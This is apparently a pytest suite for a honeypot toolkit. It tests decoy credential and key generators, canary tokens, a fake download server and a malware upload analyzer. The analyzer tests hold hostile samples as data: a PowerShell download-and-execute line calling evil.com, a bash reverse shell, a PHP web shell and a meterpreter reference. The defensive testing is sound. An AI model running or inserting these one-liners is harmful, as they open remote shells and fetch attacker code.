"""Tests for the Honeypot content generation and analysis modules."""

from __future__ import annotations

import json
from typing import Any

import pytest

from honeypot.content import (
    CanaryToken,
    FakeDownloadManager,
    FakeFileGenerator,
    MalwareUploadAnalyzer,
)


class TestFakeFileGenerator:
    def setup_method(self) -> None:
        self.gen = FakeFileGenerator(seed=42)

    def test_generate_credentials(self) -> None:
        result = self.gen.generate_credentials("test.local")
        assert "credentials.csv" in result
        assert "username,password,role" in result["credentials.csv"]
        assert "administrator" in result["credentials.csv"]
        assert "@test.local" in result["credentials.csv"]

    def test_generate_database_dump(self) -> None:
        result = self.gen.generate_database_dump("testdb")
        assert "testdb.sql" in result
        assert "CREATE DATABASE" in result["testdb.sql"]
        assert "INSERT INTO" in result["testdb.sql"]

    def test_generate_config_file(self) -> None:
        result = self.gen.generate_config_file("myapp")
        assert "myapp_config.json" in result
        config = json.loads(result["myapp_config.json"])
        assert config["app_name"] == "myapp"
        assert "server" in config
        assert "database" in config
        assert "api_keys" in config
        assert "_notice" in config

    def test_generate_private_key_rsa(self) -> None:
        result = self.gen.generate_private_key("RSA")
        assert "id_rsa" in result
        assert "BEGIN RSA PRIVATE KEY" in result["id_rsa"]
        assert "END RSA PRIVATE KEY" in result["id_rsa"]

    def test_generate_private_key_ecdsa(self) -> None:
        result = self.gen.generate_private_key("ECDSA")
        assert "id_ecdsa" in result
        assert "BEGIN ECDSA PRIVATE KEY" in result["id_ecdsa"]

    def test_generate_krb5_keytab(self) -> None:
        result = self.gen.generate_krb5_keytab()
        assert "krb5.keytab" in result

    def test_generate_cloud_credentials_aws(self) -> None:
        result = self.gen.generate_cloud_credentials("aws")
        assert "aws_credentials.ini" in result
        assert "aws_access_key_id" in result["aws_credentials.ini"]
        assert "DECOY_A_" in result["aws_credentials.ini"]

    def test_generate_cloud_credentials_azure(self) -> None:
        result = self.gen.generate_cloud_credentials("azure")
        assert "azure_sp_credentials.json" in result
        assert "appId" in result["azure_sp_credentials.json"]

    def test_generate_cloud_credentials_gcp(self) -> None:
        result = self.gen.generate_cloud_credentials("gcp")
        assert "gcp_service_account.json" in result
        assert "service_account" in result["gcp_service_account.json"]

    def test_generate_vpn_config(self) -> None:
        result = self.gen.generate_vpn_config()
        assert "vpn.ovpn" in result
        assert "dev tun" in result["vpn.ovpn"]
        assert "remote vpn.corp.local" in result["vpn.ovpn"]
        assert "BEGIN PRIVATE KEY" in result["vpn.ovpn"]

    def test_generate_pgp_key(self) -> None:
        result = self.gen.generate_pgp_key()
        assert "pgp_private_key.asc" in result
        assert "BEGIN PGP PRIVATE KEY BLOCK" in result["pgp_private_key.asc"]

    def test_generate_docker_config(self) -> None:
        result = self.gen.generate_docker_config()
        assert "config.json" in result
        assert "index.docker.io" in result["config.json"]

    def test_generate_git_config(self) -> None:
        result = self.gen.generate_git_config()
        assert ".git_config" in result
        assert 'url = https://github.com/' in result[".git_config"]

    def test_generate_env_file(self) -> None:
        result = self.gen.generate_env_file()
        assert ".env" in result
        assert "APP_ENV" in result[".env"]
        assert "DATABASE_URL" in result[".env"]
        assert "AWS_ACCESS_KEY_ID" in result[".env"]

    def test_generate_htpasswd(self) -> None:
        result = self.gen.generate_htpasswd()
        assert ".htpasswd" in result
        assert "admin:" in result[".htpasswd"]
        assert "HONEYPOT DECOY" in result[".htpasswd"]

    def test_generate_shadow_file(self) -> None:
        result = self.gen.generate_shadow_file()
        assert "shadow" in result
        assert "root:$6$" in result["shadow"]
        assert "admin:$6$" in result["shadow"]

    def test_generate_shadow_file_custom(self) -> None:
        result = self.gen.generate_shadow_file(usernames=["testuser"])
        assert "testuser:$6$" in result["shadow"]

    def test_generate_all(self) -> None:
        result = self.gen.generate_all()
        assert "credentials.csv" in result
        assert ".env" in result
        assert "vpn.ovpn" in result
        assert len(result) >= 10


class TestCanaryToken:
    def setup_method(self) -> None:
        self.token = CanaryToken()

    def test_create_token(self) -> None:
        t = self.token.create_token("password", "Test Token", "extra")
        assert t["token_type"] == "password"
        assert t["name"] == "Test Token"
        assert t["payload"] == "extra"
        assert t["triggered"] is False
        assert t["trigger_count"] == 0

    def test_create_token_invalid_type(self) -> None:
        with pytest.raises(ValueError):
            self.token.create_token("invalid_type", "x")

    def test_get_tokens_empty(self) -> None:
        assert self.token.get_tokens() == []

    def test_get_tokens(self) -> None:
        self.token.create_token("aws_key", "AWS Key")
        tokens = self.token.get_tokens()
        assert len(tokens) == 1
        assert tokens[0]["name"] == "AWS Key"

    def test_get_token_exists(self) -> None:
        t = self.token.create_token("api_key", "API Key")
        result = self.token.get_token(t["token_id"])
        assert result is not None
        assert result["name"] == "API Key"

    def test_get_token_missing(self) -> None:
        assert self.token.get_token("nonexistent") is None

    def test_verify_access_no_match(self) -> None:
        result = self.token.verify_access("wrong_value", "10.0.0.1")
        assert result["triggered"] is False
        assert result["token_info"] is None

    def test_verify_access_match(self) -> None:
        t = self.token.create_token("email", "Email Token")
        result = self.token.verify_access(t["token_value"], "10.0.0.1", "curl/7.0")
        assert result["triggered"] is True
        assert result["token_info"]["name"] == "Email Token"
        assert result["alert"]["source_ip"] == "10.0.0.1"
        assert result["alert"]["user_agent"] == "curl/7.0"

    def test_verify_access_multiple_triggers(self) -> None:
        t = self.token.create_token("url", "URL Token")
        self.token.verify_access(t["token_value"], "1.1.1.1")
        result = self.token.verify_access(t["token_value"], "2.2.2.2")
        assert result["token_info"]["trigger_count"] == 2

    def test_get_triggered_tokens(self) -> None:
        t = self.token.create_token("password", "Trigger Me")
        assert self.token.get_triggered_tokens() == []
        self.token.verify_access(t["token_value"], "10.0.0.1")
        triggered = self.token.get_triggered_tokens()
        assert len(triggered) == 1
        assert triggered[0]["name"] == "Trigger Me"
        assert len(triggered[0]["access_events"]) == 1

    def test_create_honeytoken_file(self) -> None:
        result = self.token.create_honeytoken_file("secrets.txt")
        assert "secrets.txt" in result
        assert "CANARY_TOKEN" in result["secrets.txt"]
        assert "HONEYPOT CANARY FILE" in result["secrets.txt"]

    def test_embed_in_document(self) -> None:
        t = self.token.create_token("custom", "Doc Token")
        content = "Original document content"
        result = self.token.embed_in_document(content, t["token_id"])
        assert result.startswith(content + "\n<!-- HONEYPOT CANARY | id=")
        assert t["token_id"] in result

    def test_embed_in_document_invalid_id(self) -> None:
        with pytest.raises(ValueError, match="Unknown token ID"):
            self.token.embed_in_document("content", "bad_id")

    def test_get_stats_empty(self) -> None:
        stats = self.token.get_stats()
        assert stats["total_tokens"] == 0
        assert stats["trigger_rate"] == 0.0

    def test_get_stats(self) -> None:
        t1 = self.token.create_token("password", "P1")
        self.token.create_token("aws_key", "AK")
        self.token.verify_access(t1["token_value"], "1.1.1.1")
        stats = self.token.get_stats()
        assert stats["total_tokens"] == 2
        assert stats["triggered_tokens"] == 1
        assert stats["trigger_rate"] == 0.5
        assert stats["by_type"]["password"] == 1
        assert stats["by_type"]["aws_key"] == 1


class TestFakeDownloadManager:
    def setup_method(self) -> None:
        self.mgr = FakeDownloadManager()

    def test_register_and_serve(self) -> None:
        self.mgr.register_download(
            "/test.txt",
            lambda: "hello world",
            "test.txt",
            "1KB",
        )
        result = self.mgr.serve_download("/test.txt")
        assert result is not None
        assert result["filename"] == "test.txt"
        assert result["content"] == "hello world"
        assert result["content_type"] == "text/plain"
        assert result["download_count"] == 1

    def test_serve_missing_path(self) -> None:
        assert self.mgr.serve_download("/nonexistent") is None

    def test_serve_increments_counter(self) -> None:
        self.mgr.register_download("/x", lambda: "data", "x.txt", "1KB")
        self.mgr.serve_download("/x")
        self.mgr.serve_download("/x")
        result = self.mgr.serve_download("/x")
        assert result["download_count"] == 3

    def test_guess_mime(self) -> None:
        self.mgr.register_download("/f.json", lambda: "{}", "data.json", "1KB")
        result = self.mgr.serve_download("/f.json")
        assert result["content_type"] == "application/json"

    def test_guess_mime_unknown(self) -> None:
        self.mgr.register_download("/f.xyz", lambda: "", "file.xyz", "1KB")
        result = self.mgr.serve_download("/f.xyz")
        assert result["content_type"] == "application/octet-stream"

    def test_get_default_downloads(self) -> None:
        self.mgr.get_default_downloads()
        result = self.mgr.serve_download("/download/config.xml")
        assert result is not None
        assert "config.xml" in result["filename"]
        assert result["content_type"] == "application/xml"

    def test_get_stats_empty(self) -> None:
        stats = self.mgr.get_stats()
        assert stats["total_downloads"] == 0
        assert stats["registered_files"] == 0

    def test_get_stats(self) -> None:
        self.mgr.register_download("/a", lambda: "a", "a.txt", "1KB")
        self.mgr.register_download("/b", lambda: "b", "b.txt", "2KB")
        self.mgr.serve_download("/a")
        self.mgr.serve_download("/a")
        self.mgr.serve_download("/b")
        stats = self.mgr.get_stats()
        assert stats["total_downloads"] == 3
        assert stats["registered_files"] == 2
        assert stats["most_popular"]["path"] == "/a"

    def test_human_size(self) -> None:
        assert FakeDownloadManager._human_size(500) == "500.0B"
        assert FakeDownloadManager._human_size(2048) == "2.0KB"

    def test_generate_tarball_content(self) -> None:
        result = FakeDownloadManager.generate_tarball_content({
            "a.txt": "hello",
            "b.txt": "world",
        })
        assert isinstance(result, str)
        assert len(result) > 0
        assert "BEGIN FILE" not in result  # it's base64 encoded
        # Verify it decodes correctly
        import base64
        decoded = base64.b64decode(result).decode()
        assert "BEGIN FILE: a.txt" in decoded
        assert "hello" in decoded
        assert "END FILE: b.txt" in decoded


class TestMalwareUploadAnalyzer:
    def setup_method(self) -> None:
        self.analyzer = MalwareUploadAnalyzer()

    def test_analyze_clean_text(self) -> None:
        result = self.analyzer.analyze_file("readme.txt", b"Hello, this is a clean file.", "10.0.0.1")
        assert result["filename"] == "readme.txt"
        assert result["file_type"] == "text"
        assert result["verdict"] in ("clean", "suspicious")
        assert result["source_ip"] == "10.0.0.1"

    def test_analyze_elf_binary(self) -> None:
        elf_header = b"\x7fELF\x02\x01\x01\x00" + b"\x00" * 100
        result = self.analyzer.analyze_file("payload.elf", elf_header, "10.0.0.1")
        assert result["file_type"] == "ELF executable"
        assert result["malicious_score"] > 0.0

    def test_analyze_pe_binary(self) -> None:
        pe_header = b"MZ\x90\x00" + b"\x00" * 200
        result = self.analyzer.analyze_file("malware.exe", pe_header, "10.0.0.5")
        assert "PE (MZ) executable" in result["file_type"] or "executable" in result["file_type"]
        assert result["source_ip"] == "10.0.0.5"

    def test_analyze_powershell_malware(self) -> None:
        content = b"Invoke-Expression (New-Object Net.WebClient).DownloadString('http://evil.com/payload.ps1')"
        result = self.analyzer.analyze_file("script.ps1", content, "1.2.3.4")
        indicator_types = [i["type"] for i in result["suspicious_indicators"]]
        assert "powershell" in indicator_types
        assert "urls" in indicator_types

    def test_analyze_php_webshell(self) -> None:
        content = b'<?php system($_GET["cmd"]); ?>'
        result = self.analyzer.analyze_file("shell.php", content, "10.0.0.1")
        yara_names = [y["rule_name"] for y in result["yara_matches"]]
        assert "webshell_php" in yara_names
        assert result["verdict"] in ("likely_malicious", "suspicious", "clean")

    def test_analyze_reverse_shell(self) -> None:
        content = b"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"
        result = self.analyzer.analyze_file("shell.sh", content, "10.0.0.1")
        yara_names = [y["rule_name"] for y in result["yara_matches"]]
        assert "bash_reverse_shell" in yara_names

    def test_analyze_meterpreter(self) -> None:
        content = b"meterpreter reverse_tcp payload"
        result = self.analyzer.analyze_file("payload.bin", content, "10.0.0.1")
        yara_names = [y["rule_name"] for y in result["yara_matches"]]
        assert "meterpreter_reverse_shell" in yara_names

    def test_analyze_empty_file(self) -> None:
        result = self.analyzer.analyze_file("empty.bin", b"", "10.0.0.1")
        assert result["file_type"] == "empty"
        assert result["verdict"] == "clean"

    def test_analyze_text_content(self) -> None:
        result = self.analyzer.analyze_text_content("echo hello", "script.sh")
        assert result["size"] == 10

    def test_entropy_uniform(self) -> None:
        entropy = MalwareUploadAnalyzer._calculate_entropy(b"\x00\x00\x00\x00")
        assert entropy == 0.0

    def test_entropy_high(self) -> None:
        entropy = MalwareUploadAnalyzer._calculate_entropy(bytes(range(256)))
        assert entropy > 7.5

    def test_entropy_empty(self) -> None:
        assert MalwareUploadAnalyzer._calculate_entropy(b"") == 0.0

    def test_detect_file_type_magic(self) -> None:
        ft, mime = self.analyzer._detect_file_type(b"\x7fELF\x00\x00\x00\x00\x00\x00\x00")
        assert "ELF" in ft

    def test_detect_file_type_shebang(self) -> None:
        ft, mime = self.analyzer._detect_file_type(b"#!/bin/bash\necho hello")
        assert ft == "shell script"

    def test_detect_file_type_json(self) -> None:
        ft, mime = self.analyzer._detect_file_type(b'{"key": "value"}')
        assert ft == "JSON data"

    def test_calculate_malicious_score(self) -> None:
        score = MalwareUploadAnalyzer._calculate_malicious_score(
            [{"type": "test", "severity": "HIGH"}],
            [{"rule_name": "test_rule", "severity": "CRITICAL", "description": "test"}],
            7.6, 1000,
        )
        assert score > 0.0

    def test_classify(self) -> None:
        assert MalwareUploadAnalyzer._classify(0.9) == "malicious"
        assert MalwareUploadAnalyzer._classify(0.6) == "likely_malicious"
        assert MalwareUploadAnalyzer._classify(0.3) == "suspicious"
        assert MalwareUploadAnalyzer._classify(0.1) == "clean"

    def test_suggest_actions_malicious(self) -> None:
        actions = MalwareUploadAnalyzer._suggest_actions(
            "malicious",
            [{"type": "executable_header", "severity": "HIGH", "detail": "PE header"}],
            [{"rule_name": "c2_beacon_url", "severity": "CRITICAL", "description": "C2 URL"}],
            "PE executable",
        )
        assert any("Block source IP immediately" in a for a in actions)
        assert any("Quarantine file" in a for a in actions)
        assert any("Escalate to SOC" in a for a in actions)
        assert any("Scan with up-to-date antivirus" in a for a in actions)

    def test_suggest_actions_benign(self) -> None:
        actions = MalwareUploadAnalyzer._suggest_actions(
            "clean", [], [], "text",
        )
        assert any("Log and archive" in a for a in actions)

    def test_get_upload_stats_empty(self) -> None:
        stats = self.analyzer.get_upload_stats()
        assert stats["total_uploads"] == 0

    def test_get_upload_stats(self) -> None:
        self.analyzer.analyze_file("clean.txt", b"clean", "1.1.1.1")
        self.analyzer.analyze_file("mal.exe", b"MZ" + b"\x00" * 200, "2.2.2.2")
        stats = self.analyzer.get_upload_stats()
        assert stats["total_uploads"] == 2
        assert stats["average_score"] > 0.0

    def test_generate_alert(self) -> None:
        analysis = {
            "filename": "evil.exe",
            "sha256": "a" * 64,
            "verdict": "malicious",
            "malicious_score": 0.95,
            "source_ip": "10.0.0.9",
            "file_type": "PE executable",
            "entropy": 7.8,
            "suspicious_indicators": [],
            "yara_matches": [],
            "suggested_actions": ["Block IP"],
        }
        alert = MalwareUploadAnalyzer.generate_alert(analysis)
        assert alert["severity"] == "CRITICAL"
        assert alert["verdict"] == "malicious"
        assert alert["sha256"] == "a" * 64
        assert "evil.exe" in alert["message"]
